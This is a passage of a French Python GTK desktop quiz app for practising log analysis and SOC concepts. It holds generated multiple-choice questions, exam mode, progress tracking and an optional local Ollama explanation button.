    ("Que veut dire « persistance » dans une intrusion ?", "L'attaquant se ménage un moyen de revenir (compte, clé SSH, tâche cron…)", ["Il bloque le pare-feu", "Il vole le disque dur", "Il éteint la machine"], "Créer un compte, ajouter une clé dans authorized_keys ou une tâche cron : c'est de la persistance."),
    ("Qu'est-ce que le cadre MITRE ATT&CK ?", "Un catalogue des tactiques et techniques utilisées par les attaquants", ["Un antivirus", "Un système d'exploitation", "Un langage de programmation"], "ATT&CK range les techniques d'attaque (reconnaissance, accès initial, persistance, exfiltration…) pour parler le même langage."),
    ("Que fait le premier niveau d'un SOC (N1) ?", "Trier les alertes et décider lesquelles remontent", ["Réécrire le code des applications", "Installer les imprimantes", "Négocier les contrats"], "Le N1 fait le tri : faux positif ou vrai incident à transmettre au N2."),
    ("Que signifie « exfiltration » ?", "Sortir des données volées vers l'extérieur", ["Entrer dans le réseau", "Chiffrer un disque", "Effacer des logs"], "Exfiltration : l'attaquant emporte les données (par curl, scp, DNS, cloud…)."),
    ("Pourquoi une attaque venant d'une IP Tor ou VPN est-elle difficile à attribuer ?", "L'IP vue dans les logs n'est pas celle de la vraie personne", ["Les logs sont chiffrés", "Le pare-feu les efface", "Elles n'ont pas d'IP"], "Dans les logs on voit l'IP de sortie du VPN/Tor : il faut d'autres indices pour remonter à l'origine."),
]


def g_soc(rng):
    pr, bonne, mauv, ex = rng.choice(SOC)
    return choix(THEMES[5], pr, bonne, mauv, ex, "Élimine d'abord les réponses qui ne parlent pas du bon sujet.", rng)


GENERATEURS = {THEMES[0]: g_ssh, THEMES[1]: g_web, THEMES[2]: g_pf, THEMES[3]: g_sudo, THEMES[4]: g_chrono, THEMES[5]: g_soc}


def question(theme, rng=None, evite=""):
    rng = rng or random
    for _ in range(12):
        q = GENERATEURS[theme](rng)
        if q["prompt"] != evite: return q
    return q


def examen(rng=None, n=NB_EXAMEN):
    rng = rng or random
    vus, out = set(), []
    for i in range(n * 6):
        q = GENERATEURS[THEMES[i % len(THEMES)] if i < len(THEMES) else rng.choice(THEMES)](rng)
        if q["prompt"] not in vus: vus.add(q["prompt"]); out.append(q)
        if len(out) == n: break
    rng.shuffle(out)
    return out


# ═══════════════════════════ mémoire ═══════════════════════════
class Memoire:
    def __init__(self, chemin=None):
        self.chemin = chemin or MEM
        self.d = {"stats": {}, "serie_max": 0, "examens": []}
        try:
            with open(self.chemin, encoding="utf-8") as f: lu = json.load(f)
            if isinstance(lu, dict):
                for k in self.d:
                    if isinstance(lu.get(k), type(self.d[k])): self.d[k] = lu[k]
        except (OSError, ValueError):
            pass

    def sauver(self):
        try:
            os.makedirs(os.path.dirname(self.chemin), exist_ok=True)
            tmp = self.chemin + ".tmp"
            with open(tmp, "w", encoding="utf-8") as f: json.dump(self.d, f, ensure_ascii=False, indent=1)
            os.replace(tmp, self.chemin)
        except OSError:
            pass

    def noter(self, theme, reussi, serie):
        s = self.d["stats"].setdefault(theme, {"ok": 0, "tot": 0})
        s["tot"] += 1; s["ok"] += 1 if reussi else 0
        self.d["serie_max"] = max(self.d["serie_max"], serie)
        self.sauver()

    def exam(self, score, total, secondes):
        self.d["examens"] = ([{"score": score, "total": total, "s": int(secondes), "t": int(time.time())}] + self.d["examens"])[:20]
        self.sauver()

    def stats(self, theme):
        s = self.d["stats"].get(theme, {"ok": 0, "tot": 0}); return s["ok"], s["tot"]


# ═══════════════════════════ IA locale (même moteur que l'Atelier de code) ═══════════════════════════
def charger_atelier():
    spec = importlib.util.spec_from_file_location("atelier_code", os.path.join(ICI, "Atelier.py"))
    m = importlib.util.module_from_spec(spec); spec.loader.exec_module(m); return m


_sv = importlib.util.spec_from_file_location("suivi_ia", os.path.join(ICI, "SuiviIA.py")); SuiviIA = importlib.util.module_from_spec(_sv); _sv.loader.exec_module(SuiviIA)


def prompt_ia(q, reponse_donnee=""):
    t = f"Exercice d'analyse de journaux (logs) : {q['prompt']}\n"
    if q.get("bloc"): t += f"Journal :\n{q['bloc']}\n"
    t += f"Bonne réponse : {q['answers'][0]}\n"
    if reponse_donnee: t += f"Mon essai : {reponse_donnee}\n"
    return t + "Explique-moi pas à pas, simplement et en français, comment repérer cette réponse dans le journal (quelle ligne regarder, pourquoi). Maximum 8 lignes."


# ═══════════════════════════ fenêtre ═══════════════════════════
EXTRA_CSS = """
.qtexte { font-size: 16px; font-weight: 700; }
.qbloc { font-family: monospace; font-size: 13px; background-color: #101119; border: 1px solid #2a2d3e; border-radius: 8px; padding: 10px 14px; }
.bon { color: #5dcaa5; font-weight: 700; } .mauvais { color: #f06a6a; font-weight: 700; } .indice { color: #f2c06b; }
button.choix { padding: 8px 14px; font-size: 14px; }
button.choix-ok { background-color: #17382d; border-color: #5dcaa5; color: #d7fff0; }
button.choix-ko { background-color: #4a1f26; border-color: #f06a6a; color: #ffc9c9; }
"""


def fenetre(demarrage=""):
    import gi
    gi.require_version("Gtk", "3.0"); gi.require_version("Gdk", "3.0")
    from gi.repository import Gtk, Gdk, GLib
    GLib.set_prgname("atelier-logs")
    V, H = Gtk.Orientation.VERTICAL, Gtk.Orientation.HORIZONTAL
    at = charger_atelier()
    mem = Memoire()

    class App:
        def __init__(self):
            self.theme = THEMES[0]; self.q = None; self.essais = 0; self.fini = False; self.serie = 0
            self.exam = None; self.flux = None; self.boutons_choix = []
            css = at.teinter_css(at.CSS + EXTRA_CSS)
            p = Gtk.CssProvider()
            try: p.load_from_data(css.encode())
            except Exception:
                bon = ""
                for regle in re.findall(r"[^{}]+\{[^{}]*\}", css):
                    try: Gtk.CssProvider().load_from_data(regle.encode()); bon += regle
                    except Exception: pass
                p = Gtk.CssProvider()
                try: p.load_from_data(bon.encode())
                except Exception: pass
            Gtk.StyleContext.add_provider_for_screen(Gdk.Screen.get_default(), p, Gtk.STYLE_PROVIDER_PRIORITY_USER)
            self.win = Gtk.Window(title="Atelier logs"); self.win.set_default_size(1160, 780)
            self.win.connect("destroy", self.quitter); self.win.connect("key-press-event", self.touche)
            hb = Gtk.HeaderBar(); hb.set_show_close_button(True); hb.set_title("Atelier logs Sica")
            b = Gtk.Button(label="❓"); b.connect("clicked", self.aide); hb.pack_start(b); self.win.set_titlebar(hb)
            racine = Gtk.Box(orientation=V); self.win.add(racine)
            corps = Gtk.Box(orientation=H); racine.pack_start(corps, True, True, 0)
            corps.pack_start(self.cote(), False, False, 0); corps.pack_start(self.centre(), True, True, 0)
            self.barre = self.cls(Gtk.Label(label=""), "muted", "barre"); self.barre.set_xalign(0); self.barre.set_margin_start(12); self.barre.set_margin_top(6); self.barre.set_margin_bottom(6)
            racine.pack_start(self.barre, False, False, 0)

        def cls(self, w, *n):
            for x in n: w.get_style_context().add_class(x)
            return w

        def lbl(self, t="", *n, wrap=True):
            l = Gtk.Label(label=t); l.set_xalign(0); l.set_line_wrap(wrap); return self.cls(l, *n)

        def cote(self):
            c = self.cls(Gtk.Box(orientation=V, spacing=4), "cote"); c.set_size_request(250, -1); c.set_border_width(10)
            c.pack_start(self.lbl("THÈMES", "section"), False, False, 4)
            self.liste = Gtk.ListBox(); self.rows = []
            for t in THEMES + ["🎯 Mode examen"]:
                row = Gtk.ListBoxRow(); bx = Gtk.Box(spacing=6); bx.set_border_width(3)
                n = Gtk.Label(label=t); n.set_xalign(0); n.set_line_wrap(True); cpt = self.cls(Gtk.Label(label=""), "muted")
                bx.pack_start(n, True, True, 0); bx.pack_end(cpt, False, False, 0); row.add(bx); self.liste.add(row); self.rows.append(cpt)
            self.liste.connect("row-selected", self.theme_choisi)
            sc = Gtk.ScrolledWindow(); sc.set_policy(Gtk.PolicyType.NEVER, Gtk.PolicyType.AUTOMATIC); sc.add(self.liste); c.pack_start(sc, True, True, 0)
            self.prog = self.lbl("", "muted"); c.pack_start(self.prog, False, False, 4)
            return c

        def centre(self):
            c = Gtk.Box(orientation=V, spacing=10); c.set_border_width(16)
            self.entete = self.lbl("", "section"); c.pack_start(self.entete, False, False, 0)
            carte = self.cls(Gtk.Box(orientation=V, spacing=10), "carte"); carte.set_border_width(14)
            self.qtxt = self.lbl("", "qtexte"); self.qtxt.set_selectable(True); carte.pack_start(self.qtxt, False, False, 0)
            self.qbloc = self.cls(Gtk.Label(label=""), "qbloc"); self.qbloc.set_xalign(0); self.qbloc.set_line_wrap(True); self.qbloc.set_selectable(True); carte.pack_start(self.qbloc, False, False, 0)
            self.choix_box = Gtk.Box(orientation=V, spacing=6); carte.pack_start(self.choix_box, False, False, 0)
            self.texte_box = Gtk.Box(spacing=8)
            self.entree = Gtk.Entry(); self.entree.connect("activate", self.valider)
            self.b_verif = self.cls(Gtk.Button(label="Vérifier"), "lancer"); self.b_verif.connect("clicked", self.valider)
            self.texte_box.pack_start(self.entree, True, True, 0); self.texte_box.pack_start(self.b_verif, False, False, 0); carte.pack_start(self.texte_box, False, False, 0)
            c.pack_start(carte, False, False, 0)
            self.retour = self.lbl("", wrap=True); self.retour.set_selectable(True); c.pack_start(self.retour, False, False, 0)
            act = Gtk.Box(spacing=8)
            self.b_indice = Gtk.Button(label="💡 Indice"); self.b_indice.connect("clicked", self.indice)
            self.b_sol = Gtk.Button(label="👁 Voir la réponse"); self.b_sol.connect("clicked", self.solution)
            self.b_ia = self.cls(Gtk.Button(label="🧠 Expliquer avec mon IA locale"), "ia"); self.b_ia.connect("clicked", self.ia)
            self.b_suiv = self.cls(Gtk.Button(label="Suivant ➜"), "lancer"); self.b_suiv.connect("clicked", self.suivant)
            for b in (self.b_indice, self.b_sol, self.b_ia): act.pack_start(b, False, False, 0)
            act.pack_end(self.b_suiv, False, False, 0); c.pack_start(act, False, False, 0)
            self.suivi = SuiviIA.creer(at, Gtk, GLib, lambda: prompt_ia(self.q, self.entree.get_text()),
                                       lambda: (lambda t: t[1:].strip() if t.startswith("🧠") else "")(self.retour.get_text()), self.b_ia)
            c.pack_start(self.suivi, False, False, 0)
            return c

        # ───── démarrage et navigation ─────
        def demarrer(self):
            self.win.show_all(); self.maj_stats()
            self.liste.select_row(self.liste.get_row_at_index(len(THEMES) if demarrage == "examen" else 0))
            if self.q is None: self.nouvelle() if demarrage != "examen" else self.lancer_examen()   # (au cas où GTK n'a pas émis le signal)
            Gtk.main()

        def theme_choisi(self, _lb, row):
            if row is None: return
            i = row.get_index()
            if i == len(THEMES): self.lancer_examen()
            else: self.exam = None; self.theme = THEMES[i]; self.nouvelle()

        def maj_stats(self):
            for i, t in enumerate(THEMES):
                ok, tot = mem.stats(t); self.rows[i].set_text(f"{ok}/{tot}" if tot else "")
            e = mem.d["examens"]; self.rows[len(THEMES)].set_text(f"{e[0]['score']}/{e[0]['total']}" if e else "")
            ok = sum(mem.stats(t)[0] for t in THEMES); tot = sum(mem.stats(t)[1] for t in THEMES)
            self.prog.set_text(f"Réussies du premier coup : {ok} sur {tot}\nMeilleure série : {mem.d['serie_max']}")
            self.barre.set_text(f"Série en cours : {self.serie}   ·   Entrée = valider ou passer à la suite   ·   Échap = quitter")

        def lancer_examen(self):
            self.exam = {"qs": examen(), "i": 0, "score": 0, "t0": time.time(), "rep": []}; self.nouvelle()

        def nouvelle(self):
            if self.flux: self.flux["stop"] = True
            self.essais = 0; self.fini = False
            if self.exam:
                if self.exam["i"] >= len(self.exam["qs"]): return self.fin_examen()
                self.q = self.exam["qs"][self.exam["i"]]
                self.entete.set_text(f"🎯 EXAMEN · question {self.exam['i'] + 1} sur {len(self.exam['qs'])} · score {self.exam['score']}")
            else:
                self.q = question(self.theme, evite=self.q["prompt"] if self.q else ""); self.entete.set_text(self.theme.upper())
            q = self.q
            self.qtxt.set_text(q["prompt"]); self.qbloc.set_text(q.get("bloc", "")); self.qbloc.set_visible(bool(q.get("bloc")))
            for ch in self.choix_box.get_children(): self.choix_box.remove(ch)
            self.boutons_choix = []
            if q["type"] == "choice":
                for o in q["options"]:
                    b = self.cls(Gtk.Button(label=o), "choix"); b.get_child().set_xalign(0); b.connect("clicked", lambda _b, o=o: self.repondre(o))
                    self.choix_box.pack_start(b, False, False, 0); self.boutons_choix.append(b)
            self.choix_box.show_all(); self.choix_box.set_visible(q["type"] == "choice")
            self.texte_box.set_visible(q["type"] == "text"); self.entree.set_text(""); self.entree.set_placeholder_text(q.get("placeholder", ""))
            self.retour.set_text(""); self.b_indice.set_sensitive(not self.exam); self.b_sol.set_sensitive(not self.exam)
            self.b_indice.set_visible(not self.exam); self.b_sol.set_visible(not self.exam)
            self.b_ia.set_visible(False); self.b_suiv.set_visible(False); self.b_verif.set_sensitive(True)
            if q["type"] == "text": self.entree.grab_focus()
            self.maj_stats()

        def valider(self, *_):
            if self.q and self.q["type"] == "text":
                if self.fini: return self.suivant()
                self.repondre(self.entree.get_text())

        def repondre(self, rep):
            if self.fini or not self.q: return
            ok = verifier(self.q, rep)
            for b in self.boutons_choix:
                if b.get_label() == rep: self.cls(b, "choix-ok" if ok else "choix-ko")
            if ok:
                if self.essais == 0 and not self.exam: self.serie += 1; mem.noter(self.theme, True, self.serie)
                if self.exam: self.exam["score"] += 1; self.exam["rep"].append((self.q["prompt"], True, rep, self.q["answers"][0], self.q["explain"]))
                self.finir("✅ Bravo !\n" + self.q["explain"], "bon")
                return
            self.essais += 1
            if self.exam:
                self.exam["rep"].append((self.q["prompt"], False, rep, self.q["answers"][0], self.q["explain"]))
                self.finir(f"❌ Ce n'était pas ça. Bonne réponse : {self.q['answers'][0]}\n{self.q['explain']}", "mauvais", rate=True); return
            if self.essais == 1:
                self.serie = 0; mem.noter(self.theme, False, 0)
                self.retour.set_text("❌ Pas tout à fait. 💡 " + self.q["hint"] + "\nRéessaie !"); self.maj_stats()
            else:
                self.finir(f"❌ Toujours pas. La réponse : {self.q['answers'][0]}\n{self.q['explain']}", "mauvais", rate=True)

        def finir(self, texte, style, rate=False):
            self.fini = True; self.retour.set_text(texte)
            ctx = self.retour.get_style_context()
            for s in ("bon", "mauvais"): ctx.remove_class(s)
            ctx.add_class(style)
            for b in self.boutons_choix:
                if b.get_label() in self.q["answers"]: self.cls(b, "choix-ok")
            if self.q["type"] == "text": self.b_verif.set_sensitive(False)
            self.b_suiv.set_visible(True); self.b_ia.set_visible(not self.exam); self.b_suiv.grab_focus(); self.maj_stats()

        def indice(self, *_):
            if self.q: self.retour.set_text("💡 " + self.q["hint"])

        def solution(self, *_):
            if not self.q or self.fini: return
            if self.essais == 0: self.serie = 0; mem.noter(self.theme, False, 0)
            self.essais = 2; self.finir(f"👁 La réponse : {self.q['answers'][0]}\n{self.q['explain']}", "indice", rate=True)

        def suivant(self, *_):
            if getattr(self, "termine", False):
                self.termine = False; self.b_suiv.set_label("Suivant ➜"); return self.lancer_examen()
            if self.exam: self.exam["i"] += 1
            self.nouvelle()

        def fin_examen(self):
            e = self.exam; sec = time.time() - e["t0"]; mem.exam(e["score"], len(e["qs"]), sec); self.maj_stats()
            fautes = [r for r in e["rep"] if not r[1]]
            txt = f"🎯 Examen terminé : {e['score']} / {len(e['qs'])} en {int(sec // 60)} min {int(sec % 60):02d} s.\n"
            txt += "Aucune erreur, bravo !" if not fautes else "À revoir :\n" + "\n".join(f"• {p} → {r}" for p, _, _, r, _ in fautes)
            self.entete.set_text("🎯 EXAMEN · terminé"); self.qtxt.set_text(f"{e['score']} / {len(e['qs'])}"); self.qbloc.set_visible(False)
            self.choix_box.set_visible(False); self.texte_box.set_visible(False); self.retour.set_text(txt)
            self.b_suiv.set_visible(False); self.b_ia.set_visible(False); self.exam = None
            self.termine = True; self.b_suiv.set_label("🔁 Nouvel examen"); self.b_suiv.set_visible(True)

        def aide(self, *_):
            d = Gtk.MessageDialog(parent=self.win, flags=Gtk.DialogFlags.MODAL, message_type=Gtk.MessageType.INFO, buttons=Gtk.ButtonsType.CLOSE, text="Atelier logs")
            d.format_secondary_text("Choisis un thème à gauche : un journal (log) fabriqué à l'instant apparaît avec une question. Réponds (clic sur un choix, ou saisie + Entrée).\n"
                                    "• Les journaux sont FAUX et générés au hasard : rien n'est lu sur ton PC, aucune attaque réelle. Le programme connaît l'attaque cachée et te corrige.\n"
                                    "• Au 1er échec : un indice. Au 2e : la réponse expliquée. 💡 / 👁 pour les demander toi-même.\n"
                                    "• Pense au vrai réflexe d'analyste : repérer l'IP qui revient, compter, lire les codes, remettre dans l'ordre.\n"
                                    "• 🎯 Mode examen : 10 questions mélangées, chronométrées, avec la liste de ce qu'il faut revoir.\n"
                                    "• 🧠 Expliquer avec mon IA locale : ton Ollama te montre quelle ligne regarder (rien ne quitte ton PC).\n"
                                    "• Progression : ~/.local/share/atelier-code/logs.json")
            d.run(); d.destroy()

        # ───── IA locale ─────
        def ia(self, *_):
            if self.flux: self.flux["stop"] = True; return
            if not self.q: return
            self.flux = {"stop": False}; f = self.flux; q = self.q
            self.b_ia.set_label("⏹ Arrêter"); self.retour.set_text("🧠 L'IA réfléchit… (quelques secondes sur le processeur)")
            threading.Thread(target=self.ia_travail, args=(f, q), daemon=True).start()

        def ia_travail(self, f, q):
            if not at.ollama_pret(): GLib.idle_add(self.ia_fin, f, "", "Ollama ne répond pas. Lance-le avec :  ollama serve"); return
            try:
                t = at.discuter([{"role": "user", "content": prompt_ia(q, self.entree.get_text())}], at.modele_ia(),
                                lambda x: GLib.idle_add(self.ia_morceau, f, x), lambda: f["stop"])
                GLib.idle_add(self.ia_fin, f, t, "")
            except Exception as ex:
                GLib.idle_add(self.ia_fin, f, "", str(ex))

        def ia_morceau(self, f, t):
            if self.flux is f: self.retour.set_text("🧠 " + t)
            return False

        def ia_fin(self, f, t, err):
            if self.flux is not f: return False
            self.flux = None; self.b_ia.set_label("🧠 Expliquer avec mon IA locale")
            if err: self.retour.set_text("⚠️ " + err)
            elif t: self.retour.set_text("🧠 " + t.strip())
            return False

        def touche(self, _w, ev):
            if ev.keyval == Gdk.KEY_Escape: self.win.destroy(); return True
            if ev.keyval in (Gdk.KEY_Return, Gdk.KEY_KP_Enter) and self.fini and not isinstance(self.win.get_focus(), Gtk.Entry): self.suivant(); return True
            return False

        def quitter(self, *_):
            if self.flux: self.flux["stop"] = True
            mem.sauver(); Gtk.main_quit()

    app = App(); app.demarrer(); return app


def une_seule_fenetre():
    moi = os.getpid()
    for pid in subprocess.run(["pgrep", "-f", "UserScripts/Logs.py"], capture_output=True, text=True).stdout.split():
        if int(pid) != moi:
            subprocess.run(["hyprctl", "dispatch", "hl.dsp.focus({ window = 'class:^(atelier-logs)$' })"], capture_output=True); return True
    return False


if __name__ == "__main__":
    arg = sys.argv[1] if len(sys.argv) > 1 else ""
    if arg in ("-h", "--help"): print(__doc__); sys.exit(0)
    if une_seule_fenetre(): sys.exit(0)
    fenetre(arg)
